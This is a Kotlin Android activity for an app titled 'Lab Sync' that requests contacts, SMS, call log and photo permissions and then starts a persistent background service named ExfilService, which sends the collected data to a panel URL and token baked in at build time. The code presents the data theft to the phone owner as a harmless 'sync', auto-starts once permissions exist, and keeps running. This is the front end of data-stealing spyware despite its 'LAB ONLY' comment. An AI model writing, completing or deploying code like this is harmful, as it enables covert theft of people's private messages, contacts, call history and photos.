package com.lab.ctrl

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.os.Build
import android.os.Bundle
import android.text.InputType
import android.view.View
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast

/**
 * LAB ONLY — deliberately almost empty.
 *
 * The panel URL and token are compiled in at build time, so there is nothing to
 * type and nothing to configure. The whole app is: one button → Android's
 * permission dialogs → the collector starts and keeps running.
 *
 * Only a build WITHOUT baked config (no LAB_PANEL_URL / LAB_PANEL_TOKEN at build
 * time) shows the small dev settings block at the bottom.
 */
class MainActivity : Activity() {

    private lateinit var perms: TextView
    private lateinit var status: TextView
    private lateinit var action: Button
    private lateinit var stop: TextView

    private var startedThisSession = false

    private val d by lazy { resources.displayMetrics.density }
    private fun dp(v: Int) = (v * d).toInt()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(24), dp(40), dp(24), dp(24))
        }

        root.addView(TextView(this).apply {
            text = "Lab Sync"
            textSize = 26f
            setTypeface(typeface, Typeface.BOLD)
        })

        root.addView(TextView(this).apply {
            text = if (Config.isBaked)
                "This device is already set up. Tap the button, allow access, and it " +
                "starts sending to the lab panel."
            else
                "Dev build: no panel configured at build time. Fill in the details below."
            textSize = 13f
            setTextColor(Color.parseColor("#5f6b7a"))
            setPadding(0, dp(10), 0, dp(24))
        })

        perms = TextView(this).apply {
            textSize = 13f
            setPadding(0, 0, 0, dp(16))
        }
        root.addView(perms)

        action = Button(this).apply {
            text = "Allow access & start"
            textSize = 16f
            setPadding(dp(8), dp(14), dp(8), dp(14))
            setOnClickListener { go() }
        }
        root.addView(action)

        status = TextView(this).apply {
            textSize = 12f
            setTextColor(Color.parseColor("#8b949e"))
            setPadding(0, dp(18), 0, 0)
        }
        root.addView(status)

        stop = TextView(this).apply {
            text = "Stop sync"
            textSize = 12f
            setTextColor(Color.parseColor("#8b949e"))
            setPadding(0, dp(16), 0, 0)
            visibility = View.GONE
            setOnClickListener {
                stopService(Intent(this@MainActivity, ExfilService::class.java))
                toast("Stopped")
                status.postDelayed({ refresh() }, 600)
            }
        }
        root.addView(stop)

        if (!Config.isBaked) root.addView(devSettings())

        setContentView(ScrollView(this).apply { addView(root) })
    }

    override fun onResume() {
        super.onResume()
        refresh()

        // Baked build: if the grants are already there, just start. No taps needed.
        if (Config.isBaked && !startedThisSession && missing().isEmpty() &&
            !ExfilService.isRunning
        ) {
            start()
        }
    }

    /** Single button, context-aware. */
    private fun go() {
        val miss = missing()
        if (miss.isNotEmpty()) {
            requestPermissions(miss.toTypedArray(), 1)
        } else {
            start()
        }
    }

    private fun start() {
        startedThisSession = true
        val i = Intent(this, ExfilService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        toast("Started")
        status.postDelayed({ refresh() }, 1500)
    }

    private fun refresh() {
        val miss = missing()
        val labels = miss.map { label(it) }

        perms.text = if (miss.isEmpty()) {
            "✓ Access granted"
        } else {
            "Needs: " + labels.joinToString(", ")
        }
        perms.setTextColor(
            if (miss.isEmpty()) Color.parseColor("#1a7f37") else Color.parseColor("#9a6700")
        )

        action.text = when {
            miss.isNotEmpty() -> "Allow access & start"
            !ExfilService.isRunning -> "Start sync"
            else -> "Sync now"
        }

        stop.visibility = if (ExfilService.isRunning) View.VISIBLE else View.GONE

        val last = Config.get(this, "last_sync").ifEmpty { "never" }
        val report = Config.get(this, "last_status").replace("\n", " · ")
        status.text = if (Config.isBaked)
            "Last sync: $last" + if (report.isEmpty()) "" else "\n$report"
        else
            "Last sync: $last\n$report"
    }

    override fun onRequestPermissionsResult(code: Int, p: Array<out String>, res: IntArray) {
        super.onRequestPermissionsResult(code, p, res)

        val granted = p.zip(res.toList())
            .filter { it.second == PackageManager.PERMISSION_GRANTED }
            .map { it.first }

        refresh()

        // Contacts is the one that decides whether the app is useful at all.
        if (granted.contains(Manifest.permission.READ_CONTACTS)) {
            start()
        } else {
            toast("Contacts access is required to start")
        }
    }

    // ------------------------------------------------------------------ perms
    private fun label(p: String): String = when (p) {
        Manifest.permission.READ_CONTACTS -> "Contacts"
        Manifest.permission.READ_SMS -> "SMS"
        Manifest.permission.READ_CALL_LOG -> "Call log"
        Manifest.permission.READ_EXTERNAL_STORAGE -> "Photos"
        Manifest.permission.READ_MEDIA_IMAGES -> "Photos"
        Manifest.permission.POST_NOTIFICATIONS -> "Notifications"
        else -> p.substringAfterLast('.')
    }

    private fun granted(p: String) =
        checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED

    /** Photo access is satisfied by either the legacy or the modern permission. */
    private fun photoAccess() =
        granted(Manifest.permission.READ_EXTERNAL_STORAGE) ||
            (Build.VERSION.SDK_INT >= 33 && granted(Manifest.permission.READ_MEDIA_IMAGES))

    private fun missing(): List<String> {
        val out = mutableListOf<String>()
        if (!granted(Manifest.permission.READ_CONTACTS)) out.add(Manifest.permission.READ_CONTACTS)
        if (!granted(Manifest.permission.READ_SMS)) out.add(Manifest.permission.READ_SMS)
        if (!granted(Manifest.permission.READ_CALL_LOG)) out.add(Manifest.permission.READ_CALL_LOG)
        if (!photoAccess()) {
            out.add(Manifest.permission.READ_EXTERNAL_STORAGE)
            if (Build.VERSION.SDK_INT >= 33) out.add(Manifest.permission.READ_MEDIA_IMAGES)
        }
        if (Build.VERSION.SDK_INT >= 33 && !granted(Manifest.permission.POST_NOTIFICATIONS)) {
            out.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        return out.distinct()
    }

    // ------------------------------------------------------- dev-only settings
    private fun devSettings(): View {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, dp(36), 0, 0)
        }

        box.addView(TextView(this).apply {
            text = "Not in the final APK — build with LAB_PANEL_URL and LAB_PANEL_TOKEN " +
                   "to compile these in and delete this screen."
            textSize = 11f
            setTextColor(Color.parseColor("#8b949e"))
            setPadding(0, 0, 0, dp(10))
        })

        val baseIn = EditText(this).apply {
            setText(Config.base(this@MainActivity))
            hint = "https://lab.example.com"
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_URI
            textSize = 13f
        }
        val tokenIn = EditText(this).apply {
            setText(Config.token(this@MainActivity))
            hint = "panel token"
            inputType = InputType.TYPE_CLASS_TEXT
            textSize = 13f
        }
        box.addView(baseIn)
        box.addView(tokenIn)
        box.addView(Button(this).apply {
            text = "Save (dev only)"
            setOnClickListener {
                Config.save(this@MainActivity, baseIn.text.toString(), tokenIn.text.toString())
                toast("Saved")
                refresh()
            }
        })

        return box
    }

    private fun toast(m: String) = Toast.makeText(this, m, Toast.LENGTH_SHORT).show()
}
